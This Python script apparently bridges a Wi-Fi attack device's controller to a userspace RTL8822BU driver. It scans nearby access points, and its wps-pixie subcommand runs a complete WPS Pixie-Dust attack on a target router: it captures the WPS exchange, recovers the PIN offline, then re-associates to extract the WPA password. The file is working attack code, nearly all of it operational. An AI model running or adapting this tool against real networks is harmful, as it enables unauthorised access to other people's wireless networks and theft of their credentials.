#!/usr/bin/env python3
"""Headless wifit3 engine bridge for the WiFi Box controller.

Uses the vendored wifit3 userspace RTL8822BU driver (PyUSB) when the card has
been handed to userland by tools/wifit3_handoff.sh (kernel rtw88_8822bu is
blacklisted and no wlan0 netdev exists).

Subcommands (stdout is JSON lines; logs go to stderr):
  scan [--duration S] [--band both|2.4|5]
  wps-pixie --bssid B --essid E --channel C [--timeout S]

Only WPS Pixie + one PIN verification is used: no online PIN brute-force.
"""
from __future__ import annotations

import argparse
import asyncio
from dataclasses import replace
import json
import logging
from pathlib import Path
import signal
import sys
import threading
import time

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / 'vendor' / 'wifit3_engine'))

import usb.core  # noqa: E402

from wifit3.campaigns.wps.pins import COMMON_PINS  # noqa: E402
from wifit3.campaigns.wps.pixie import recover_pin  # noqa: E402
from wifit3.campaigns.wps.registrar import AttemptOutcome, PinResult, WpsRegistrar  # noqa: E402
from wifit3.chips import rtl8822bu_dkms  # noqa: E402
from wifit3.device.backend import usb_backend  # noqa: E402
from wifit3.dot11.mac import str_to_mac  # noqa: E402
from wifit3.dot11.wsc.assoc_ie import WPS_REQ_REGISTRAR, wps_assoc_ie  # noqa: E402
from wifit3.errors import BringUpError  # noqa: E402
from wifit3.models import AccessPoint  # noqa: E402
from wifit3.wlan.array import WlanArray  # noqa: E402
from wifit3.wlan.interface import WlanInterface  # noqa: E402
from wifit3.wlan.station import Association, WlanTransport  # noqa: E402

logging.basicConfig(level=logging.WARNING, stream=sys.stderr,
                    format='[wifit3] %(levelname)s %(message)s')
log = logging.getLogger('wifit3-bridge')

# Shared control state toggled by stdin commands / signals.
_ctl = {'stop': False, 'skip': False, 'stop_thread': False}


def _should_stop() -> bool:
    return bool(_ctl['stop'] or _ctl['skip'])


def _install_control() -> None:
    def on_signal(signum, frame):  # noqa: ARG001
        _ctl['stop'] = True

    signal.signal(signal.SIGINT, on_signal)
    signal.signal(signal.SIGTERM, on_signal)

    def read_commands():
        try:
            for line in sys.stdin:
                cmd = line.strip().lower()
                if cmd in ('stop', 'quit', 'cancel'):
                    _ctl['stop'] = True
                elif cmd == 'skip':
                    _ctl['skip'] = True
                if _ctl['stop_thread']:
                    break
        except Exception:
            pass

    threading.Thread(target=read_commands, name='bridge-stdin', daemon=True).start()


def emit(event: dict) -> None:
    print(json.dumps(event, ensure_ascii=True), flush=True)


def _pick_rtl8822bu():
    """Locate and build an unconnected WlanInterface for the RTL8822BU."""
    by_vidpid = {(entry.vid, entry.pid): entry for entry in rtl8822bu_dkms.SUPPORTED_IDS}
    backend = usb_backend()
    driver_cls = rtl8822bu_dkms.import_driver()
    for dev in backend.enumerate():
        entry = by_vidpid.get((dev.idVendor, dev.idProduct))
        if entry is None:
            continue
        entry = replace(entry, bus=dev.bus, address=dev.address)
        try:
            driver = driver_cls.from_usb_device(dev, entry)
            return WlanInterface(driver, 'wlan0', entry.description,
                                 vid=entry.vid, pid=entry.pid, dev=dev,
                                 chipset=entry.chipset, products=entry.products,
                                 bus=dev.bus, address=dev.address)
        except Exception as exc:  # noqa: BLE001
            log.warning('cannot construct RTL8822BU driver: %s', exc)
    return None


async def _open_array():
    iface = _pick_rtl8822bu()
    if iface is None:
        raise RuntimeError('RTL8822BU USB device not found (or not handed to userland)')
    try:
        ok = await iface.connect()
    except BringUpError as exc:
        raise RuntimeError('RTL8822BU bring-up failed: %s' % exc) from exc
    except usb.core.USBError as exc:
        raise RuntimeError('RTL8822BU USB access failed: %s' % exc) from exc
    if not ok:
        raise RuntimeError('RTL8822BU connect returned False')
    array = WlanArray()
    array.attach(iface)
    return array, iface


def _network_dict(ap) -> dict:
    if getattr(ap, 'ssid_bytes', None) == b'\xc2\xa0':
        ssid = '\u00a0'
    else:
        ssid = ap.ssid or ap.ssid_displayable
    enc = ap.encryption or 'Unknown'
    # Match kernel scanner's coarse WPA/WEP/OPEN labels.
    if 'WPA' in enc.upper() or 'RSN' in enc.upper():
        enc = 'WPA'
    elif enc.upper().startswith('WEP'):
        enc = 'WEP'
    elif enc.upper() in ('OPEN', ''):
        enc = 'OPEN'
    return {
        'essid': ssid,
        'bssid': (ap.bssid or '').upper(),
        'signal': ap.signal if ap.signal is not None else -100,
        'channel': str(ap.channel) if ap.channel is not None else None,
        'enc': enc,
        'wps': bool(ap.wps),
        # extra hints (kept harmlessly by the controller snapshot)
        'wps_locked': bool(ap.wps_locked),
        'wps_version': ap.wps_version,
    }


async def cmd_scan(args) -> int:
    array, iface = await _open_array()
    try:
        channels = list(iface.supported_channels or [])
        if args.band == '2.4':
            channels = [c for c in channels if c <= 14]
        elif args.band == '5':
            channels = [c for c in channels if c > 14]
        interval = 0.35
        await array.start_hopping(channels=channels or None, interval=interval,
                                  include_dfs_channels=False)
        deadline = time.monotonic() + max(1.0, args.duration)
        last_emit = 0.0
        while time.monotonic() < deadline and not _should_stop():
            await asyncio.sleep(0.2)
            now = time.monotonic()
            if now - last_emit >= 1.0:
                last_emit = now
                aps = _visible_aps(array)
                emit({'event': 'scan', 'targets': len(aps)})
        await array.stop_hopping()
        nets = [_network_dict(ap) for ap in _visible_aps(array)]
        # dedupe by bssid
        nets = list({n['bssid']: n for n in nets if n.get('bssid')}.values())
        emit({'event': 'networks', 'networks': nets})
        return 0
    finally:
        await _close_array(array, iface)


def _visible_aps(array):
    out = []
    for ap in array.get_access_points():
        if not (ap.ssid or ap.ssid_displayable):
            continue
        out.append(ap)
    return out


async def _close_array(array, iface):
    try:
        if array is not None:
            await array.close()
        elif iface is not None:
            await iface.close()
    except Exception as exc:  # noqa: BLE001
        log.debug('close failed: %s', exc)


async def _wait_for_ap(array, bssid, channel, timeout=8.0):
    """Listen briefly on the target channel to get the real beacon/AP object."""
    await array.set_channel(channel, scan=True)
    deadline = time.monotonic() + max(0.5, timeout)
    while time.monotonic() < deadline and not _should_stop():
        ap = array.access_points.get(bssid.lower()) or array.access_points.get(bssid.upper())
        if ap is None:
            for key, cand in array.access_points.items():
                if key.lower() == bssid.lower():
                    ap = cand
                    break
        if ap is not None and (ap.ssid_bytes or ap.ssid):
            return ap
        await asyncio.sleep(0.1)
    return None


def _make_fallback_ap(args, signal=None) -> AccessPoint:
    ssid_bytes = (args.essid or '').encode('utf-8')
    return AccessPoint(bssid=args.bssid, ssid=args.essid, ssid_bytes=ssid_bytes,
                       channel=int(args.channel), encryption='WPA2', wps=True,
                       wps_version=args.wps_version)


def _log_line(message, *a):
    # registrar passes already-formatted strings; do not leak to stdout or write
    # recovered credentials into logs.
    import re
    try:
        text = message % a if a else message
    except Exception:
        text = str(message)
    text = re.sub(r"PSK\s*=\s*[^\s,;]+", "PSK=***", str(text))
    log.info('%s', text)


async def _fresh_session(iface, ap, our_mac, wsc_2_0, timeout, tx_ack=True,
                         ack_resends=1):
    assoc = Association(iface, ap.bssid, ap.ssid_bytes or b"", ap,
                        our_mac=our_mac,
                        assoc_trailer_ies=wps_assoc_ie(WPS_REQ_REGISTRAR, wsc_2_0),
                        should_stop=_should_stop,
                        beacon_frame=getattr(ap, 'last_beacon_frame', None))
    assoc.start()
    if not await assoc.associate():
        assoc.stop()
        return None, None, assoc
    transport = WlanTransport(iface, str_to_mac(ap.bssid), our_mac)
    transport.start()
    reg = WpsRegistrar(transport, str_to_mac(ap.bssid), our_mac,
                       channel=ap.channel, wsc_2_0=wsc_2_0,
                       tx_ack=tx_ack, ack_resends=ack_resends if tx_ack else 0,
                       should_stop=_should_stop, log=_log_line,
                       overall_timeout=timeout)
    return reg, transport, assoc


async def cmd_wps_pixie(args) -> int:
    array = None
    iface = None
    assoc = None
    transport = None
    lease = None
    started = time.monotonic()
    timeout = max(10.0, min(float(args.timeout), 180.0))
    try:
        array, iface = await _open_array()
        emit({'event': 'phase', 'phase': 'BEACON',
              'detail': 'Listening for target beacon on channel %s' % args.channel,
              'countdown': int(timeout), 'cd_max': int(timeout)})
        ap = await _wait_for_ap(array, args.bssid, int(args.channel), timeout=8.0)
        if ap is None:
            ap = _make_fallback_ap(args)
        ap.bssid = args.bssid
        ap.channel = int(args.channel)
        if args.essid and not ap.ssid:
            ap.ssid = args.essid
            ap.ssid_bytes = args.essid.encode('utf-8')
            ap.ssid_displayable = args.essid
        wsc_2_0 = (ap.wps_version == '2.0')
        emit({'event': 'phase', 'phase': 'ASSOC',
              'detail': 'Associating over WPS registrar IE',
              'countdown': int(max(4, timeout - (time.monotonic() - started))),
              'cd_max': int(timeout)})
        lease = array.lease(channel=ap.channel, bssid=str_to_mac(ap.bssid),
                            active_monitor=True, enable_rx_acks=True)
        await lease.acquire()
        our_mac = lease.active_monitor_mac
        if our_mac is None:
            raise RuntimeError('could not establish active-monitor MAC')
        reg, transport, assoc = await _fresh_session(iface, ap, our_mac, wsc_2_0,
                                                     timeout=min(timeout, 30.0))
        if reg is None:
            reason = getattr(assoc, 'fail_reason', None) or 'association failed'
            emit({'event': 'result', 'ok': False, 'bssid': args.bssid,
                  'essid': args.essid, 'reason': ('no assoc: ' + reason)[:80],
                  'skipped': _ctl['skip'], 'cancelled': _ctl['stop']})
            return 0
        emit({'event': 'phase', 'phase': 'PIXIE',
              'detail': 'Trying WPS PIN %s to capture Pixie exchange' % COMMON_PINS[0],
              'countdown': int(max(4, timeout - (time.monotonic() - started))),
              'cd_max': int(timeout)})
        out: AttemptOutcome = await reg.try_pin(COMMON_PINS[0])
        transport.stop(); assoc.stop()
        transport = assoc = None
        if _should_stop():
            emit({'event': 'result', 'ok': False, 'bssid': args.bssid,
                  'essid': args.essid, 'reason': 'cancelled' if _ctl['stop'] else 'skipped',
                  'skipped': _ctl['skip'], 'cancelled': _ctl['stop']})
            return 0
        if out.pixie is None:
            reason = out.detail or out.result.value
            emit({'event': 'result', 'ok': False, 'bssid': args.bssid,
                  'essid': args.essid, 'reason': ('no exchange: ' + reason)[:80]})
            return 0
        emit({'event': 'phase', 'phase': 'PIXIE',
              'detail': 'Pixie exchange captured — recovering PIN offline',
              'countdown': int(max(4, timeout - (time.monotonic() - started))),
              'cd_max': int(timeout)})
        loop = asyncio.get_running_loop()
        pix = await loop.run_in_executor(None, recover_pin, out.pixie)
        if _should_stop():
            emit({'event': 'result', 'ok': False, 'bssid': args.bssid,
                  'essid': args.essid, 'reason': 'cancelled' if _ctl['stop'] else 'skipped',
                  'skipped': _ctl['skip'], 'cancelled': _ctl['stop']})
            return 0
        if pix.pin is None:
            detail = 'no pin'
            if pix.first_half:
                detail = 'partial pin first half %s' % pix.first_half
            emit({'event': 'result', 'ok': False, 'bssid': args.bssid,
                  'essid': args.essid, 'reason': detail})
            return 0
        pin = pix.pin
        emit({'event': 'phase', 'phase': 'GETPSK',
              'detail': 'PIN %s found — verifying and requesting WPA PSK' % pin,
              'countdown': int(max(4, timeout - (time.monotonic() - started))),
              'cd_max': int(timeout)})
        # Fresh session to verify the recovered PIN and read the PSK from M7.
        reg2, transport, assoc = await _fresh_session(iface, ap, our_mac, wsc_2_0,
                                                     timeout=min(timeout, 20.0))
        if reg2 is None:
            emit({'event': 'result', 'ok': True, 'pin': pin, 'psk': None,
                  'bssid': args.bssid, 'essid': args.essid,
                  'winner': 'wifit3_pixie', 'reason': 'pin only (assoc failed)'})
            return 0
        verified: AttemptOutcome = await reg2.try_pin(pin)
        if verified.result is PinResult.SUCCESS:
            emit({'event': 'phase', 'phase': 'GETPSK',
                  'detail': 'Password recovered — PIN %s' % pin,
                  'countdown': 0, 'cd_max': int(timeout)})
            emit({'event': 'result', 'ok': True, 'pin': pin,
                  'psk': verified.psk, 'bssid': args.bssid,
                  'essid': verified.ssid or args.essid,
                  'winner': 'wifit3_pixie', 'reason': 'ok'})
        else:
            emit({'event': 'result', 'ok': True, 'pin': pin, 'psk': None,
                  'bssid': args.bssid, 'essid': args.essid,
                  'winner': 'wifit3_pixie',
                  'reason': 'pin only (%s)' % (verified.detail or verified.result.value)})
        return 0
    except Exception as exc:  # noqa: BLE001
        log.exception('wps-pixie failed')
        emit({'event': 'result', 'ok': False, 'bssid': args.bssid,
              'essid': args.essid, 'reason': str(exc)[:120],
              'skipped': _ctl['skip'], 'cancelled': _ctl['stop']})
        return 0
    finally:
        if transport is not None:
            try: transport.stop()
            except Exception: pass
        if assoc is not None:
            try: assoc.stop()
            except Exception: pass
        if lease is not None:
            try: await lease.release()
            except Exception: pass
        _ctl['stop_thread'] = True
        await _close_array(array, iface)


def build_parser():
    p = argparse.ArgumentParser(prog='wifit3_bridge')
    sub = p.add_subparsers(dest='command', required=True)
    sc = sub.add_parser('scan')
    sc.add_argument('--duration', type=float, default=15.0)
    sc.add_argument('--band', choices=('both', '2.4', '5'), default='both')
    w = sub.add_parser('wps-pixie')
    w.add_argument('--bssid', required=True)
    w.add_argument('--essid', default='')
    w.add_argument('--channel', type=int, required=True)
    w.add_argument('--timeout', type=float, default=60.0)
    w.add_argument('--wps-version', default=None)
    return p


def main(argv=None):
    args = build_parser().parse_args(argv)
    _install_control()
    try:
        if args.command == 'scan':
            return asyncio.run(cmd_scan(args))
        if args.command == 'wps-pixie':
            return asyncio.run(cmd_wps_pixie(args))
    except Exception as exc:  # noqa: BLE001
        emit({'event': 'result', 'ok': False, 'error': str(exc)[:160],
              'reason': str(exc)[:160]})
        return 1
    return 2


if __name__ == '__main__':
    raise SystemExit(main())
